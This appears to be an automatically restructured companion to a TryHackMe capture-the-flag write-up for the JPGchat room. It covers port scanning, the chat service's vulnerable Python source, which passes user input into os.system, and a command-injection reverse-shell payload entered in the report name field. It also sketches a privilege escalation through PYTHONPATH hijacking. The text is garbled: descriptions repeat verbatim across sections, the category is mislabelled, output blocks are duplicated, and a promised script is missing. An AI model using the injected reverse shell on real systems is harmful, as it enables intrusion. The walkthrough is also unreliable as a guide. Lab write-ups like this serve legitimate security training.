# JPGchat

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CA69079A7AE6A638`
> Repository: xnomas/TryHackMe-Writeups
> Original path: JPGchat/README.md
> Source: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/JPGchat/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: osint

**Category:** `osint`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Time to start with an nmap -sC -sV -vv -oN nmap.txt $IP scan: So here we connect to the chatting service:

## Concept

Time to start with an nmap -sC -sV -vv -oN nmap.txt $IP scan: So here we connect to the chatting service:

## Objective

Reproduce the documented solution for JPGchat and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enum
- Enum (command 2)
- OSINT
- OSINT (command 2)

## Tools

nmap, netcat, python, strings

## Phases

### enumeration: Enum

Time to start with an nmap -sC -sV -vv -oN nmap.txt $IP scan: So here we connect to the chatting service:

```bash
Nmap scan report for {target_ip}
Host is up, received reset ttl 63 (0.047s latency).
Scanned at 2021-02-28 16:19:04 EST for 9s
Not shown: 998 closed ports
Reason: 998 resets
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 63 OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 fe:cc:3e:20:3f:a2:f8:09:6f:2c:a3:af:fa:32:9c:94 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDXqRxJhw/1rrvXuEkXF+agfTYMZrCisS01Z9EWAv8j6Cxjd00jBeaTGD/OsyuWUGwIqC0duALIIccwQfG2DjyrJCIPYyXyRiTbTSbqe07wX6qnnxV4xBmKdu8SxVlPKqVN36gQtbHWQqk9M45sej0M3Qz2q5ucrQVgWsjxYflYI1GZg7DSuWbI9/GNJPugt96uxupK0pJiJXNG26sM+w0BdF/DHlWFxG0Z+2CMqSlNt4EA2hlgBWKzGxvKbznJsapdtrAvKxBF6WOfz/FdLMQa7f28UOSs2NnUDrpz8Xhdqz2fj8RiV+gnywm8rkIzT8FOcMTGfsvOHoR8lVFvp5mj
|   256 e8:18:0c:ad:d0:63:5f:9d:bd:b7:84:b8:ab:7e:d1:97 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBD2CCqg8ac3eDsePDO27TM9OweWbaqytzrMyj+RbwDCHaAmfvhbA0CqTGdTIBAsVG6ect+OlqwgOvmTewS9ihB8=
|   256 82:1d:6b:ab:2d:04:d5:0b:7a:9b:ee:f4:64:b5:7f:64 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIXcEOgRyLk02uwr8mYrmAmFsUGPSUw1MHEDeH5qmcxv
3000/tcp open  ppp?    syn-ack ttl 63
| fingerprint-strings:
|   GenericLines, NULL:
|     Welcome to JPChat
|     source code of this service can be found at our admin's github
|     MESSAGE USAGE: use [MESSAGE] to message the (currently) only channel
|_    REPORT USAGE: use [REPORT] to report someone to the admins (with proof)
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3000-TCP:V=7.91%I=7%D=2/28%Time=603C08CF%P=x86_64-pc-linux-gnu%r(NU
SF:LL,E2,"Welcome\x20to\x20JPChat\nthe\x20source\x20code\x20of\x20this\x20
SF:service\x20can\x20be\x20found\x20at\x20our\x20admin's\x20github\nMESSAG
SF:E\x20USAGE:\x20use\x20\[MESSAGE\]\x20to\x20message\x20the\x20\(currentl
SF:y\)\x20only\x20channel\nREPORT\x20USAGE:\x20use\x20\[REPORT\]\x20to\x20
SF:report\x20someone\x20to\x20the\x20admins\x20\(with\x20proof\)\n")%r(Gen
SF:ericLines,E2,"Welcome\x20to\x20JPChat\nthe\x20source\x20code\x20of\x20t
SF:his\x20service\x20can\x20be\x20found\x20at\x20our\x20admin's\x20github\
SF:nMESSAGE\x20USAGE:\x20use\x20\[MESSAGE\]\x20to\x20message\x20the\x20\(c
SF:urrently\)\x20only\x20channel\nREPORT\x20USAGE:\x20use\x20\[REPORT\]\x2
SF:0to\x20report\x20someone\x20to\x20the\x20admins\x20\(with\x20proof\)\n"
SF:);
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

### enumeration: Enum (command 2)

Time to start with an nmap -sC -sV -vv -oN nmap.txt $IP scan: So here we connect to the chatting service:

```bash
nc $IP 3000
Welcome to JPChat
the source code of this service can be found at our admin's github
MESSAGE USAGE: use [MESSAGE] to message the (currently) only channel
REPORT USAGE: use [REPORT] to report someone to the admins (with proof)
```

### analysis: OSINT

So we are supposed to look for the admin's github. Quickly jumping on GitHub and searching for JPGchat does the trick. Here.

```py
#!/usr/bin/env python3

import os

print ('Welcome to JPChat')
print ('the source code of this service can be found at our admin\'s github')

def report_form():

	print ('this report will be read by Mozzie-jpg')
	your_name = input('your name:\n')
	report_text = input('your report:\n')
	os.system("bash -c 'echo %s > /opt/jpchat/logs/report.txt'" % your_name)
	os.system("bash -c 'echo %s >> /opt/jpchat/logs/report.txt'" % report_text)

def chatting_service():

	print ('MESSAGE USAGE: use [MESSAGE] to message the (currently) only channel')
	print ('REPORT USAGE: use [REPORT] to report someone to the admins (with proof)')
	message = input('')

	if message == '[REPORT]':
		report_form()
	if message == '[MESSAGE]':
		print ('There are currently 0 other users logged in')
		while True:
			message2 = input('[MESSAGE]: ')
			if message2 == '[REPORT]':
				report_form()

chatting_service()
```

### analysis: OSINT (command 2)

So we are supposed to look for the admin's github. Quickly jumping on GitHub and searching for JPGchat does the trick. Here.

```bash
nc $IP 3000
Welcome to JPChat
the source code of this service can be found at our admin's github
MESSAGE USAGE: use [MESSAGE] to message the (currently) only channel
REPORT USAGE: use [REPORT] to report someone to the admins (with proof)
[REPORT]
this report will be read by Mozzie-jpg 								<-- Oh, this was a good hint :P
your name:
```

### exploitation: Foothold

So the exploit is as follows:

Documented artifact:
your name:
hi;bash -i >& /dev/tcp/{target_ip}/8888 0>&1;
your report:
something
hi

### privilege_escalation: Privesc

So who are we and what can we do? So I moved to /dev/shm/ as that has lmost guaranteed write access and created the following compare.py script:

```bash
wes@ubuntu-xenial:~$ cd /opt/development/
wes@ubuntu-xenial:/opt/development$ ls -l
total 4
-rw-r--r-- 1 root root 93 Jan 15 18:58 test_module.py
```

**Expected:** wes@ubuntu-xenial:/$ id
uid=1001(wes) gid=1001(wes) groups=1001(wes)
wes@ubuntu-xenial:/$ sudo -l
Matching Defaults entries for wes on ubuntu-xenial:
    mail_badpass, env_keep+=PYTHONPATH

User wes may run the following commands on ubuntu-xenial:
    (root) SETENV: NOPASSWD: /usr/bin/python3 /opt/development/test_module.py

### privilege_escalation: Privesc (command 2)

So who are we and what can we do? So I moved to /dev/shm/ as that has lmost guaranteed write access and created the following compare.py script:

```python
#!/usr/bin/env python3

from compare import *

print(compare.Str('hello', 'hello', 'hello'))
```

**Expected:** wes@ubuntu-xenial:/$ id
uid=1001(wes) gid=1001(wes) groups=1001(wes)
wes@ubuntu-xenial:/$ sudo -l
Matching Defaults entries for wes on ubuntu-xenial:
    mail_badpass, env_keep+=PYTHONPATH

User wes may run the following commands on ubuntu-xenial:
    (root) SETENV: NOPASSWD: /usr/bin/python3 /opt/development/test_module.py

### privilege_escalation: Privesc (command 3)

So who are we and what can we do? So I moved to /dev/shm/ as that has lmost guaranteed write access and created the following compare.py script:

```bash
wes@ubuntu-xenial:/opt/development$ find / -type f 2>/dev/null | grep compare.py
/usr/lib/python3.5/compare.py
/usr/lib/python2.7/dist-packages/lxml/doctestcompare.pyc
/usr/lib/python2.7/dist-packages/lxml/doctestcompare.py
```

**Expected:** wes@ubuntu-xenial:/$ id
uid=1001(wes) gid=1001(wes) groups=1001(wes)
wes@ubuntu-xenial:/$ sudo -l
Matching Defaults entries for wes on ubuntu-xenial:
    mail_badpass, env_keep+=PYTHONPATH

User wes may run the following commands on ubuntu-xenial:
    (root) SETENV: NOPASSWD: /usr/bin/python3 /opt/development/test_module.py

## Source

- Repository: `xnomas/TryHackMe-Writeups`
- Path: `JPGchat/README.md`
- Commit: `32b0e52657a746cd5ceeb229f0b1c4faa27e68b1`
- URL: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/JPGchat/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
